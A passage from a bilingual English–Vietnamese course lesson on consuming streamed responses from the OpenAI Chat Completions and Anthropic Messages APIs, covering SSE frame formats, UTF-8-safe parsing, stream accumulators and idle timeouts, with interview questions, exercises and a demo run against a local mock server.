      <li><em>Common mistake:</em> Saying "streaming uses WebSockets" — LLM APIs stream over standard one-way HTTP SSE, not WebSockets.</li>
    </ul>
  </li>
  <li><strong>[Fresher → 1 year] "How do OpenAI Chat Completions and Anthropic Messages differ in how they stream text and report token <code>usage</code>?"</strong>
    <ul>
      <li><em>Model answer:</em> OpenAI sends unnamed <code>data:</code> frames with <code>choices[0].delta.content</code>, ends with <code>data: [DONE]</code>, and omits <code>usage</code> unless you explicitly pass <code>stream_options: { include_usage: true }</code> (which adds a final chunk with <code>choices: []</code>). Anthropic uses named SSE lifecycle events (<code>message_start</code> → <code>content_block_start</code> → <code>content_block_delta</code> → <code>content_block_stop</code> → <code>message_delta</code> → <code>message_stop</code>, plus <code>ping</code>), and splits usage across two events: <code>input_tokens</code> in <code>message_start</code> and <code>output_tokens</code> in <code>message_delta</code>.</li>
      <li><em>Follow-up "why":</em> "Why do you need <code>usage</code> in streaming mode if you already estimated tokens before sending?" — Estimators diverge across tokenizers (especially Vietnamese diacritics) and miss hidden reasoning tokens or gateway wrappers; real billing alerts and caps must log actual usage from the provider.</li>
      <li><em>Common mistake:</em> Claiming Anthropic returns both input and output tokens in <code>message_stop</code>, or assuming OpenAI includes <code>usage</code> automatically when <code>stream: true</code>.</li>
    </ul>
  </li>
  <li><strong>[1–2 years] "You wrote a raw <code>fetch</code> + <code>ReadableStream</code> SSE consumer in Node.js. In production, Vietnamese text occasionally shows broken characters or random <code>JSON.parse</code> errors. Why, and how do you fix both?"</strong>
    <ul>
      <li><em>Model answer:</em> TCP packets split at arbitrary byte offsets, not UTF-8 or newline boundaries. First, calling <code>TextDecoder.decode(chunk)</code> without <code>{ stream: true }</code> breaks 3-byte Vietnamese UTF-8 characters split across two packets into <code>U+FFFD</code>. Second, parsing lines directly per chunk breaks JSON strings split across two reads. Fix: use <code>decoder.decode(value, { stream: true })</code> (plus a final <code>decoder.decode()</code> flush at EOF) and maintain a stateful string buffer splitting complete frames on normalized <code>&#92;n&#92;n</code> while retaining the trailing incomplete fragment.</li>
      <li><em>Follow-up "why":</em> "Why did it work fine on localhost with English test strings?" — Localhost sends large loopback buffers where short ASCII frames rarely split mid-character or mid-line; real WAN/proxy hops fragment packets much more aggressively.</li>
      <li><em>Common mistake:</em> Blaming the LLM model for generating broken UTF-8 instead of inspecting the client's <code>TextDecoder</code> options.</li>
    </ul>
  </li>
  <li><strong>[3+ years / Senior] "An upstream LLM stream drops its connection cleanly after 180 tokens with no <code>finish_reason</code> and no <code>[DONE]</code>. How does your backend detect this, handle persistence/billing, and protect VPS memory from runaway streams?"</strong>
    <ul>
      <li><em>Model answer:</em> Track an explicit <code>sawTerminal</code> state in a <code>StreamAccumulator</code>; if the async iterator finishes without a terminal event, mark the message <code>INCOMPLETE_STREAM</code> rather than saving it as a finished turn (and alert/log with request ID and concurrent load context). Log actual usage if received or mark <code>usage_missing</code> with an estimate for reconciliation. Protect memory and threads with three guards: a per-chunk idle timeout watchdog, a hard <code>maxChars</code> cap that aborts the upstream <code>AbortController</code> immediately, and a <code>maxBufferBytes</code> limit on the raw SSE line buffer.</li>
      <li><em>Follow-up "why":</em> "Why not simply retry the whole stream automatically when it drops at token 180?" — Because you already streamed 180 tokens to the user's screen; blindly replaying from token 1 duplicates text in the UI and doubles input token cost unless you explicitly send a reset/error event and let the UI handle it cleanly.</li>
      <li><em>Common mistake:</em> Relying solely on a <code>try/catch</code> around <code>for await</code> (missing clean mid-stream TCP closes) or relying solely on upstream <code>max_tokens</code> to cap memory.</li>
    </ul>
  </li>
</ol>

<h3>🧪 Practice (15–20 min)</h3>
<div class="callout ok">
  <ol>
    <li><strong>Inspect raw frames with tool calling:</strong> Copy <code>chay/llm-3-2-stream-api/01-soi-raw-sse-hai-api.mjs</code>, add <code>goiTool: () =&gt; ({ name: 'tra_phong', input: { phong: 'B201', ca: 'sang' } })</code> inside <code>kichBan</code> (otherwise the mock server defaults to <code>input: {}</code>, which fits in 1 single chunk so you will not see JSON fragmentation!), and pass the provider-specific <code>tools</code> shape in each request (covered in detail in Chapter 5):
      <ul>
        <li><em>OpenAI shape</em> (nests <code>name</code> &amp; <code>parameters</code> inside <code>function</code>): <code>tools: [{ type: 'function', function: { name: 'tra_phong', description: 'Look up lab room availability', parameters: { type: 'object', properties: { phong: { type: 'string' }, ca: { type: 'string' } }, required: ['phong', 'ca'] } } }]</code></li>
        <li><em>Anthropic shape</em> (top-level <code>name</code> &amp; <code>input_schema</code>): <code>tools: [{ name: 'tra_phong', description: 'Look up lab room availability', input_schema: { type: 'object', properties: { phong: { type: 'string' }, ca: { type: 'string' } }, required: ['phong', 'ca'] } }]</code></li>
      </ul>
      Observe how OpenAI sends <code>tc.id</code> and <code>tc.function.name</code> only in the first <code>delta.tool_calls</code> chunk for <code>tc.index: 0</code> followed by partial <code>tc.function.arguments</code> chunks, while Anthropic sends <code>content_block_start</code> (<code>type: "tool_use"</code>) followed by four <code>input_json_delta</code> chunks.</li>
    <li><strong>Break and fix the UTF-8 boundary yourself:</strong> Open <code>chay/llm-3-2-stream-api/03-tu-viet-sse-parser-va-bay-cat-goi.mjs</code>, change <code>SLICE_BYTES</code> from <code>7</code> to <code>3</code> and then to <code>1</code> (one single byte per chunk!). Verify that <code>parseSseEvents</code> still outputs <code>exactMatch=true</code> for the full Vietnamese sentence even at 1 byte per chunk.</li>
    <li><strong>Add OpenAI tool-call reassembly to <code>StreamAccumulator</code>:</strong> In <code>chay/llm-3-2-stream-api/04-bo-ghep-chunk-labflow-hoan-chinh.mjs</code>, extend <code>consumeOpenAiStream</code> to loop <code>for (const tc of choice?.delta?.tool_calls ?? [])</code>: key <code>toolBuffers</code> by <strong><code>tc.index</code></strong> (not array position!), call <code>acc.pushToolStart(tc.index, { id: tc.id, name: tc.function.name })</code> on the first chunk where <code>tc.id</code> / <code>tc.function?.name</code> appear, and call <code>acc.pushToolJsonDelta(tc.index, tc.function.arguments)</code> whenever <code>tc.function?.arguments</code> is non-empty. Call it against <code>srvTool</code> (via <code>new OpenAI({ baseURL: srvTool.baseURLOpenAI, apiKey: 'sk-demo', maxRetries: 0 })</code>) with the OpenAI <code>tools</code> array from step 1 and verify it reassembles <code>tra_phong({"phong":"B201","ca":"sang"})</code>.</li>
    <li><strong>Add an idle-chunk watchdog test:</strong> Add a Case <code>F</code> in <code>04-bo-ghep-chunk-labflow-hoan-chinh.mjs</code> where a local HTTP server writes 1 SSE chunk and then stalls silently for 2 seconds, while your consumer enforces a <code>200 ms</code> idle timeout via <code>AbortController</code> and exits cleanly with status <code>IDLE_TIMEOUT</code>. <em>SDK gotcha from Section 5:</em> remember that <code>openai</code> v5.23.2 (and <code>@anthropic-ai/sdk</code> v1.15.0) swallows <code>AbortError</code> inside <code>Stream.fromSSEResponse</code> and exits <code>for await</code> silently once HTTP headers have arrived (while throwing <code>APIUserAbortError</code> if aborted before headers arrive) — so store <code>abortReason = 'IDLE_TIMEOUT'</code> (or set <code>acc.abortedReason = 'IDLE_TIMEOUT'</code>) <strong>before</strong> calling <code>ac.abort()</code>, check <code>err instanceof OpenAI.APIUserAbortError</code> (or <code>err instanceof Anthropic.APIUserAbortError</code>) / <code>err?.name === 'AbortError'</code> when <code>abortReason !== null</code> (do not rely on <code>err?.name === 'APIUserAbortError'</code> because <code>openai</code> v5.23.2 leaves <code>err.name</code> as <code>'Error'</code>), and map it to status <code>'IDLE_TIMEOUT'</code> in <code>finalize()</code>.</li>
  </ol>
  <p><strong>Done when:</strong> <code>03-tu-viet-sse-parser-va-bay-cat-goi.mjs</code> prints <code>exactMatch=true</code> at <code>SLICE_BYTES = 1</code>, and your updated <code>04-bo-ghep-chunk-labflow-hoan-chinh.mjs</code> passes all 6 cases (including OpenAI tool-call reassembly and the <code>200 ms</code> idle-timeout abort) and exits in under 2 seconds.</p>
</div>

<h3>🗂 Key terms</h3>
<div class="kv-grid">
  <div class="kv"><span class="k">Server-Sent Events (SSE)</span><span class="v">A one-way HTTP streaming format (<code>text/event-stream</code>) where the server pushes text frames separated by blank lines (<code>&#92;n&#92;n</code>).</span></div>
  <div class="kv"><span class="k">Delta</span><span class="v">Only the newly generated fragment in each chunk (not the full answer repeated), keeping streaming bandwidth linear instead of quadratic.</span></div>
  <div class="kv"><span class="k">Sentinel (<code>[DONE]</code>)</span><span class="v">The non-JSON text marker OpenAI sends in its final <code>data: [DONE]</code> SSE frame to signal the stream is finished.</span></div>
  <div class="kv"><span class="k">UTF-8 Stream Decoding</span><span class="v">Calling <code>TextDecoder.decode(chunk, { stream: true })</code> so multi-byte characters (such as 3-byte Vietnamese letters) split across TCP packets are preserved instead of turning into <code>U+FFFD</code>.</span></div>
  <div class="kv"><span class="k">Stateful Frame Buffer</span><span class="v">A string buffer kept across <code>reader.read()</code> calls that extracts only complete <code>&#92;n&#92;n</code>-delimited SSE frames and holds trailing partial lines for the next read.</span></div>
  <div class="kv"><span class="k">Stream Accumulator</span><span class="v">A stateful component that reassembles text deltas, tool JSON fragments, token usage, and terminal stop reasons to decide whether a reply is complete and safe to persist.</span></div>
  <div class="kv"><span class="k">Idle Chunk Timeout</span><span class="v">A watchdog timer reset on every incoming chunk that aborts stalled sockets without cutting healthy long-running answers.</span></div>
</div>

<h3>📌 Summary</h3>
<ul>
  <li>Setting <code>stream: true</code> switches the response from one JSON body to an open <code>text/event-stream</code> (SSE) stream of incremental deltas.</li>
  <li>OpenAI sends unnamed <code>data:</code> chunks ending with <code>data: [DONE]</code> and requires <code>stream_options: { include_usage: true }</code> (yielding a final <code>choices: []</code> chunk) to report token usage; Anthropic emits a named lifecycle (<code>message_start</code> → <code>content_block_delta</code> → <code>message_delta</code> → <code>message_stop</code>) with usage split across <code>message_start</code> and <code>message_delta</code>.</li>
  <li>Official SDKs (<code>openai</code> and <code>@anthropic-ai/sdk</code>) turn SSE streams into typed <code>for await</code> iterators (plus helpers like <code>an.messages.stream().finalMessage()</code>) and filter heartbeat <code>ping</code> frames automatically.</li>
  <li>When parsing raw SSE with <code>fetch</code> + <code>ReadableStream</code>, always use <code>TextDecoder.decode(chunk, { stream: true })</code> and a stateful frame buffer normalizing <code>&#92;r&#92;n</code> — otherwise fragmented TCP packets corrupt Vietnamese characters and break JSON lines.</li>
  <li>Never trust a silent <code>for await</code> exit as "completed": track <code>sawTerminal</code>, buffer tool-call JSON fragments by <code>index</code> until completion, and distinguish <code>COMPLETED</code>, <code>TRUNCATED_MAX_TOKENS</code>, and <code>INCOMPLETE_STREAM</code> before saving to PostgreSQL.</li>
  <li>Defend your server against runaway or stalled streams (OWASP LLM10) with three client-side seatbelts: <code>maxChars</code> accumulator cap + <code>AbortController</code>, <code>maxBufferBytes</code> line cap, and a per-chunk idle timeout. Next up: forwarding this stream cleanly to a browser via SSE in <a href="/courses/llm-apps/learn?lessonSlug=llm-3-3-sse-web">Lesson 3.3</a>!</li>
</ul>

<a class="link-card" href="https://platform.openai.com/docs/api-reference/chat" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">OpenAI API Reference — Chat Completions &amp; Streaming</span><span class="lc-sub">Official schema for <code>stream</code>, <code>stream_options.include_usage</code>, <code>ChatCompletionChunk</code>, <code>finish_reason</code>, and <code>data: [DONE]</code>.</span></span>
</a>
<a class="link-card" href="https://docs.anthropic.com/en/api/messages" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">Anthropic Docs — Messages API &amp; Streaming Events</span><span class="lc-sub">Official specification for Anthropic's SSE state machine: <code>message_start</code>, <code>content_block_delta</code>, <code>ping</code>, <code>message_delta</code>, and <code>message_stop</code>.</span></span>
</a>
<a class="link-card" href="https://html.spec.whatwg.org/multipage/server-sent-events.html" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">WHATWG HTML Living Standard — Server-Sent Events</span><span class="lc-sub">The authoritative parsing rules for SSE fields (<code>event</code>, <code>data</code>, comments, CRLF/LF line endings, and leading space stripping).</span></span>
</a>
<a class="link-card" href="https://developer.mozilla.org/en-US/docs/Web/API/Server-sent_events" target="_blank" rel="noopener">
  <span class="lc-ico">📘</span>
  <span class="lc-body"><span class="lc-title">MDN Web Docs — Server-Sent Events</span><span class="lc-sub">Clear reference on how <code>text/event-stream</code> works over HTTP and how browsers consume streamed events.</span></span>
</a>
<a class="link-card" href="https://genai.owasp.org/llm-top-10/" target="_blank" rel="noopener">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">OWASP Top 10 for LLM Applications</span><span class="lc-sub">Security guidance including LLM05 (Improper Output Handling) and LLM10 (Unbounded Consumption) when consuming streamed LLM output.</span></span>
</a>
</div>

<div class="ml-vi">
<span class="eyebrow">Chương 3 · Bài 3.2 · Phản hồi dạng streaming</span>
<h2>Khi bật stream: true thì dây mạng thật sự trả về gì — và cách đọc, ghép từng chunk an toàn</h2>
<p class="lead">Ở <a href="/courses/llm-apps/learn?lessonSlug=llm-3-1-vi-sao-streaming">Bài 3.1</a>, bạn đã thấy rõ <em>vì sao</em> streaming xoá được cảnh chờ 8 giây màn hình trắng và chặn cơn bão bấm gửi lại tốn gấp 3 lần token. Giờ ta mở nắp máy ra xem bên trong. Khi bạn thêm <code>stream: true</code> vào request, LLM không trả về một cục JSON duy nhất nữa mà đẩy liên tục các khung <strong>Server-Sent Events (SSE — sự kiện đẩy từ server)</strong> nhỏ xíu. Học xong bài này, bạn sẽ soi tận mắt định dạng đường dây của cả <strong>OpenAI Chat Completions</strong> lẫn <strong>Anthropic Messages</strong>, đọc từng event/chunk (mẩu dữ liệu) gọn gàng bằng SDK chính thức, tự viết bộ phân tích (parser) SSE trên <code>fetch</code> + <code>ReadableStream</code> không làm vỡ chữ tiếng Việt khi gói mạng bị cắt vụn, và dựng bộ ghép <code>StreamAccumulator</code> chịu được cả mảnh JSON gọi tool, cắt bởi <code>max_tokens</code> lẫn đứt luồng giữa chừng.</p>

<h3>1. Bật stream: true gửi đi gì — và dây mạng thật sự trả về gì?</h3>
<p>Hãy liên tưởng cho dễ nhớ: lời gọi LLM không stream giống như <strong>gửi một lá thư dán kín phong bì</strong> — model viết xong đủ năm đoạn văn, dán tem rồi giao cho backend của bạn đúng một thân <code>application/json</code> hoàn chỉnh. Khi bạn bật <code>stream: true</code>, hợp đồng giao nhận đổi thành <strong>băng chuyền các phong bì nhỏ đánh thứ tự</strong>: server trả ngay mã HTTP <code>200</code> cùng header <code>Content-Type: text/event-stream</code>, rồi hễ sinh thêm được mẩu chữ nào là đẩy ngay một khung văn bản cách nhau bởi dòng trống (<code>&#92;n&#92;n</code>).</p>
<p>Trước khi viết dòng code đọc stream nào, hãy nhìn kỹ hai chi tiết bắt buộc ở phía <em>request gửi đi</em>:</p>
<ul>
  <li><strong>OpenAI Chat Completions (<code>POST /v1/chat/completions</code>):</strong> Gửi <code>stream: true</code>. Nếu bạn cần lấy số token thật (<code>prompt_tokens</code>, <code>completion_tokens</code>) để ghi sổ chi phí, bạn <strong>bắt buộc</strong> phải gửi thêm <code>stream_options: { include_usage: true }</code> — thiếu dòng này, OpenAI không trả trường <code>usage</code> ở bất kỳ chunk nào!</li>
  <li><strong>Anthropic Messages (<code>POST /v1/messages</code>):</strong> Gửi <code>stream: true</code> kèm trường <code>max_tokens</code> bắt buộc (<a href="/courses/llm-apps/learn?lessonSlug=llm-0-1-goi-api-dau-tien">Bài 0.1</a>). Anthropic luôn trả số token thật nhưng <em>tách làm hai nơi</em>: <code>input_tokens</code> nằm ở sự kiện đầu tiên (<code>message_start</code>), còn <code>output_tokens</code> nằm ở sự kiện áp chót (<code>message_delta</code>).</li>
</ul>

<div class="callout ok"><p>↪ Đã học ở <a href="/courses/api-design/learn?lessonSlug=api-10-3-realtime">API &amp; System Design 10.4 — API thời gian thực: polling, SSE hay WebSocket</a>: khung dây cơ bản của SSE (<code>id:</code>, <code>event:</code>, <code>data:</code>, ngăn cách khung bằng dòng trống, dòng chú thích <code>: ping</code> giữ kết nối). Bài này không giảng lại phần nền đó mà đi sâu hẳn vào <strong>hai "phương ngữ" SSE của API LLM</strong> — cách OpenAI và Anthropic đóng gói từng mảnh chữ (delta), mảnh JSON gọi tool, lý do dừng và số token bên trong khung SSE, cùng cách đọc và ghép chúng lại cho đúng.</p></div>

<p>Theo dõi trọn vòng đời một câu trả lời dạng stream từ lúc gửi request tới lúc đóng kết nối:</p>
<div class="lz-flow">
  <div class="lz-step"><span class="lz-k">Bước 1 · Gửi đi</span><span class="lz-t">Bật stream: true</span><span class="lz-d">Backend gửi <code>POST</code> có <code>stream: true</code> (OpenAI thêm <code>stream_options: { include_usage: true }</code>; Anthropic bắt buộc có <code>max_tokens</code>).</span></div>
  <div class="lz-step"><span class="lz-k">Bước 2 · Mở luồng</span><span class="lz-t">HTTP 200 text/event-stream</span><span class="lz-d">Nhà cung cấp trả header ngay và mở luồng: OpenAI gửi chunk chứa <code>role: "assistant"</code>; Anthropic gửi <code>message_start</code> (chứa <code>input_tokens</code>) rồi <code>content_block_start</code>.</span></div>
  <div class="lz-step"><span class="lz-k">Bước 3 · Nhận mảnh</span><span class="lz-t">Các delta chảy liên tục</span><span class="lz-d">Mỗi khung chỉ chứa <em>phần chữ mới sinh thêm</em> (delta — phần chênh lệch), không lặp lại từ đầu: <code>choices[0].delta.content</code> (OpenAI) hoặc <code>delta.text</code> / <code>delta.partial_json</code> (Anthropic). Có thể xen kẽ khung <code>ping</code> giữ kết nối.</span></div>
  <div class="lz-step"><span class="lz-k">Bước 4 · Chốt sổ</span><span class="lz-t">Lý do dừng + Usage + Đóng</span><span class="lz-d">OpenAI gửi <code>finish_reason</code>, rồi chunk <code>choices: []</code> chứa <code>usage</code> (nếu có bật), cuối cùng là dấu hiệu <code>data: [DONE]</code>. Anthropic gửi <code>content_block_stop</code> → <code>message_delta</code> (<code>stop_reason</code> + <code>output_tokens</code>) → <code>message_stop</code>.</span></div>
</div>

<p>Giữ bảng đối chiếu hai giao thức này ngay bên cạnh mỗi khi bạn tích hợp hoặc debug một cổng LLM mới:</p>
<table>
  <thead>
    <tr><th>Chi tiết giao thức</th><th>OpenAI Chat Completions</th><th>Anthropic Messages</th></tr>
  </thead>
  <tbody>
    <tr><td>Endpoint (địa chỉ gọi)</td><td><code>POST /v1/chat/completions</code></td><td><code>POST /v1/messages</code></td></tr>
    <tr><td>Tham số request</td><td><code>stream: true</code> (+ <code>stream_options: { include_usage: true }</code>)</td><td><code>stream: true</code> + <code>max_tokens</code> bắt buộc</td></tr>
    <tr><td>Dòng <code>event:</code> của SSE</td><td>Không có — mọi khung chỉ có dòng <code>data: ...</code> (lỗi nổ giữa luồng đi trong JSON dạng <code>data: {"error":{...}}</code>)</td><td>Máy trạng thái có tên rõ: <code>message_start</code>, <code>content_block_start</code>, <code>content_block_delta</code>, <code>ping</code>, <code>content_block_stop</code>, <code>message_delta</code>, <code>message_stop</code>, kèm <code>error</code> (khi lỗi nổ giữa luồng như <code>overloaded_error</code>)</td></tr>
    <tr><td>Đường dẫn lấy mảnh chữ</td><td><code>chunk.choices[0]?.delta?.content</code></td><td><code>ev.delta.text</code> khi <code>ev.type === 'content_block_delta'</code> &amp;&amp; <code>ev.delta.type === 'text_delta'</code></td></tr>
    <tr><td>Mảnh tham số gọi tool</td><td>Từng phần tử <code>tc</code> trong <code>chunk.choices[0]?.delta?.tool_calls</code>: gom theo trường <strong><code>tc.index</code></strong> (không phải vị trí mảng!), lấy <code>tc.id</code> &amp; <code>tc.function?.name</code> ở chunk đầu của mỗi <code>tc.index</code> rồi nối dần <code>tc.function?.arguments</code></td><td><code>content_block_start</code> cung cấp <code>ev.index</code>, <code>id</code> và <code>name</code>; sau đó nối dần <code>ev.delta.partial_json</code> (<code>input_json_delta</code>) theo <code>ev.index</code></td></tr>
    <tr><td>Lý do dừng</td><td><code>chunk.choices[0]?.finish_reason</code> (<code>stop</code>, <code>length</code>, <code>tool_calls</code>, <code>content_filter</code>)</td><td><code>ev.delta.stop_reason</code> trong <code>message_delta</code> (<code>end_turn</code>, <code>max_tokens</code>, <code>stop_sequence</code>, <code>tool_use</code>)</td></tr>
    <tr><td>Số token (usage)</td><td>Chỉ có khi bật <code>include_usage: true</code> → nằm ở chunk cuối có <code>choices: []</code> &amp; <code>chunk.usage</code></td><td>Tách làm 2 event: <code>message_start.message.usage.input_tokens</code> + <code>message_delta.usage.output_tokens</code></td></tr>
    <tr><td>Dấu hiệu kết thúc luồng</td><td>Chuỗi đặc biệt không phải JSON: <code>data: [DONE]</code></td><td>Event JSON <code>event: message_stop</code> (<code>{"type":"message_stop"}</code>)</td></tr>
  </tbody>
</table>

<h4>Demo 1 — Chụp X-quang từng khung SSE thô của cả hai API</h4>
<p><em>Lưu ý chung cho các demo trong bài:</em> output dưới đây chạy với <strong>máy chủ LLM giả cục bộ</strong> (<code>cong-cu/llm-gia.mjs</code>) bằng Node 22+ cùng SDK thật <code>openai</code> (v5.23.2) và <code>@anthropic-ai/sdk</code> (v1.15.0) — câu chữ và tokenizer của model thật sẽ khác (tiếng Việt có dấu thường tốn nhiều token hơn công thức ước lượng <code>ký tự / 4</code> của máy chủ giả), nhưng định dạng request/response/stream là thật; trên máy bạn đổi <code>baseURL</code> + khoá thật từ <code>process.env</code> là chạy. Toàn bộ output dưới đây được chạy thật trên máy soạn (macOS arm64, Node v26.8.1). (Nếu bạn viết demo bằng tệp <code>.ts</code>, Node chạy thẳng TypeScript xoá kiểu mặc định từ Node 22.18 / 23.6; bản Node 22 cũ hơn cần thêm cờ <code>--experimental-strip-types</code>.)</p>
<p>Chạy <code>chay/llm-3-2-stream-api/01-soi-raw-sse-hai-api.mjs</code> bằng <code>fetch</code> trần để nhìn tận mắt từng khung SSE trước khi SDK che giấu chúng:</p>
<pre><code class="language-javascript">// chay/llm-3-2-stream-api/01-soi-raw-sse-hai-api.mjs
// Demo 1: Soi đúng header HTTP và từng khung SSE thô trả về khi bật stream: true
// trên cả OpenAI Chat Completions (/v1/chat/completions) lẫn Anthropic Messages (/v1/messages).
import { batLlmGia } from '../../cong-cu/llm-gia.mjs';

const timer = setTimeout(() =&gt; process.exit(1), 15000);
timer.unref();

const srv = await batLlmGia({
  port: 18931,
  kichBan: {
    treMs: 5,
    traLoi: () =&gt; 'Phòng B201 trống sáng thứ Hai.',
  },
});

async function dumpRawStream(label, url, headers, body) {
  const res = await fetch(url, {
    method: 'POST',
    headers: { 'content-type': 'application/json', ...headers },
    body: JSON.stringify(body),
  });
  const rawText = await res.text();
  const frames = rawText.trim().split('&#92;n&#92;n');

  console.log(&#96;=== &#36;{label} ===&#96;);
  console.log(&#96;HTTP &#36;{res.status} | content-type: &#36;{res.headers.get('content-type')} | frames: &#36;{frames.length}&#96;);
  frames.forEach((frame, idx) =&gt; {
    const compact = frame.replace(/&#92;n/g, ' | ');
    console.log(&#96;  [&#36;{String(idx + 1).padStart(2, '0')}] &#36;{compact}&#96;);
  });
  console.log('');
}

try {
  await dumpRawStream(
    'OPENAI CHAT COMPLETIONS (stream: true + include_usage: true)',
    &#96;&#36;{srv.baseURLOpenAI}/chat/completions&#96;,
    { authorization: 'Bearer sk-demo' },
    {
      model: 'MODEL_CHAT',
      stream: true,
      stream_options: { include_usage: true },
      messages: [{ role: 'user', content: 'Phòng B201 sáng thứ Hai thế nào?' }],
    }
  );

  await dumpRawStream(
    'ANTHROPIC MESSAGES (stream: true)',
    &#96;&#36;{srv.baseURLAnthropic}/v1/messages&#96;,
    { 'x-api-key': 'sk-demo', 'anthropic-version': '2023-06-01' },
    {
      model: 'MODEL_CHAT',
      max_tokens: 120,
      stream: true,
      messages: [{ role: 'user', content: 'Phòng B201 sáng thứ Hai thế nào?' }],
    }
  );
} finally {
  await srv.dong();
}</code></pre>
<div class="out">=== OPENAI CHAT COMPLETIONS (stream: true + include_usage: true) ===
HTTP 200 | content-type: text/event-stream | frames: 10
  [01] data: {"id":"chatcmpl-gia-1","object":"chat.completion.chunk","created":1796187919,"model":"MODEL_CHAT","choices":[{"index":0,"delta":{"role":"assistant","content":""},"finish_reason":null}]}
  [02] data: {"id":"chatcmpl-gia-1","object":"chat.completion.chunk","created":1796187919,"model":"MODEL_CHAT","choices":[{"index":0,"delta":{"content":"Phòng "},"finish_reason":null}]}
  [03] data: {"id":"chatcmpl-gia-1","object":"chat.completion.chunk","created":1796187919,"model":"MODEL_CHAT","choices":[{"index":0,"delta":{"content":"B201 "},"finish_reason":null}]}
  [04] data: {"id":"chatcmpl-gia-1","object":"chat.completion.chunk","created":1796187919,"model":"MODEL_CHAT","choices":[{"index":0,"delta":{"content":"trống "},"finish_reason":null}]}
  [05] data: {"id":"chatcmpl-gia-1","object":"chat.completion.chunk","created":1796187919,"model":"MODEL_CHAT","choices":[{"index":0,"delta":{"content":"sáng "},"finish_reason":null}]}
  [06] data: {"id":"chatcmpl-gia-1","object":"chat.completion.chunk","created":1796187919,"model":"MODEL_CHAT","choices":[{"index":0,"delta":{"content":"thứ "},"finish_reason":null}]}
  [07] data: {"id":"chatcmpl-gia-1","object":"chat.completion.chunk","created":1796187919,"model":"MODEL_CHAT","choices":[{"index":0,"delta":{"content":"Hai."},"finish_reason":null}]}
  [08] data: {"id":"chatcmpl-gia-1","object":"chat.completion.chunk","created":1796187919,"model":"MODEL_CHAT","choices":[{"index":0,"delta":{},"finish_reason":"stop"}]}
  [09] data: {"id":"chatcmpl-gia-1","object":"chat.completion.chunk","created":1796187919,"model":"MODEL_CHAT","choices":[],"usage":{"prompt_tokens":8,"completion_tokens":8,"total_tokens":16}}
  [10] data: [DONE]

=== ANTHROPIC MESSAGES (stream: true) ===
HTTP 200 | content-type: text/event-stream | frames: 12
  [01] event: message_start | data: {"type":"message_start","message":{"id":"msg_gia-2","type":"message","role":"assistant","model":"MODEL_CHAT","content":[],"stop_reason":null,"stop_sequence":null,"usage":{"input_tokens":8,"output_tokens":1}}}
  [02] event: content_block_start | data: {"type":"content_block_start","index":0,"content_block":{"type":"text","text":""}}
  [03] event: ping | data: {"type":"ping"}
  [04] event: content_block_delta | data: {"type":"content_block_delta","index":0,"delta":{"type":"text_delta","text":"Phòng "}}
  [05] event: content_block_delta | data: {"type":"content_block_delta","index":0,"delta":{"type":"text_delta","text":"B201 "}}
  [06] event: content_block_delta | data: {"type":"content_block_delta","index":0,"delta":{"type":"text_delta","text":"trống "}}
  [07] event: content_block_delta | data: {"type":"content_block_delta","index":0,"delta":{"type":"text_delta","text":"sáng "}}
  [08] event: content_block_delta | data: {"type":"content_block_delta","index":0,"delta":{"type":"text_delta","text":"thứ "}}
  [09] event: content_block_delta | data: {"type":"content_block_delta","index":0,"delta":{"type":"text_delta","text":"Hai."}}
  [10] event: content_block_stop | data: {"type":"content_block_stop","index":0}
  [11] event: message_delta | data: {"type":"message_delta","delta":{"stop_reason":"end_turn","stop_sequence":null},"usage":{"output_tokens":8}}
  [12] event: message_stop | data: {"type":"message_stop"}</div>

<p>Hãy soi thật kỹ khung <code>[08]</code>, <code>[09]</code>, <code>[10]</code> của OpenAI và khung <code>[01]</code>, <code>[03]</code>, <code>[11]</code> của Anthropic. Chỉ cần nhìn tận mắt như vậy là bạn đã tránh được ngay ba lỗi kinh điển hay làm sập demo đồ án SWP391 (như Trợ lý LabFlow):</p>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — Gọi thẳng <code>JSON.parse()</code> lên <code>[DONE]</code> hoặc đọc <code>chunk.choices[0].delta</code> không có toán tử <code>?.</code>.</strong> Ở luồng OpenAI, khung <code>[09]</code> (khung chứa <code>usage</code>) có <code>"choices": []</code> (mảng rỗng!) nên viết <code>chunk.choices[0].delta</code> sẽ văng ngay <code>TypeError: Cannot read properties of undefined</code>, còn khung <code>[10]</code> là chuỗi chữ <code>[DONE]</code> chứ KHÔNG phải JSON hợp lệ! Luôn kiểm tra <code>if (payload === '[DONE]')</code> trước khi gọi <code>JSON.parse()</code>, và luôn dùng <code>chunk.choices[0]?.delta?.content</code>. Ngoài ra, Demo 1 chỉ dùng <code>await res.text()</code> để in toàn bộ khung ra cho bạn soi; trong ứng dụng thật TUYỆT ĐỐI KHÔNG gọi <code>res.text()</code> vì nó sẽ gom hết chữ lại tới cuối mới trả — phá sạch trải nghiệm streaming!</p></div>

<h3>2. Đọc từng event/chunk bằng SDK chính thức (OpenAI &amp; Anthropic)</h3>
<p>Ở <a href="/courses/llm-apps/learn?lessonSlug=llm-1-4-sdk-vs-http">Bài 1.4</a>, bạn đã so sánh dùng SDK chính thức với gọi HTTP trần. Riêng với streaming, SDK chính thức giúp bạn đỡ phải tự viết bộ tách khung SSE — nó biến luồng HTTP thành một <strong>async iterable</strong> (đối tượng lặp bất đồng bộ) để bạn đọc bằng <code>for await (const item of stream)</code> kèm đủ kiểu dữ liệu TypeScript.</p>
<p>Cả hai SDK đều có hai mức điều khiển bạn nên nắm rõ:</p>
<ul>
  <li><strong>SDK OpenAI (<code>openai</code> v5.23.2):</strong> Gọi <code>await oa.chat.completions.create({ ..., stream: true, stream_options: { include_usage: true } })</code> rồi lặp <code>for await (const chunk of stream)</code> để nhận từng <code>ChatCompletionChunk</code>. (SDK cũng có lớp tiện ích bậc cao hơn là <code>oa.chat.completions.stream(...)</code> kèm <code>.finalChatCompletion()</code> nếu bạn thích kiểu sự kiện callback — hàm gọi lại.)</li>
  <li><strong>SDK Anthropic (<code>@anthropic-ai/sdk</code> v1.15.0):</strong>
    <ul>
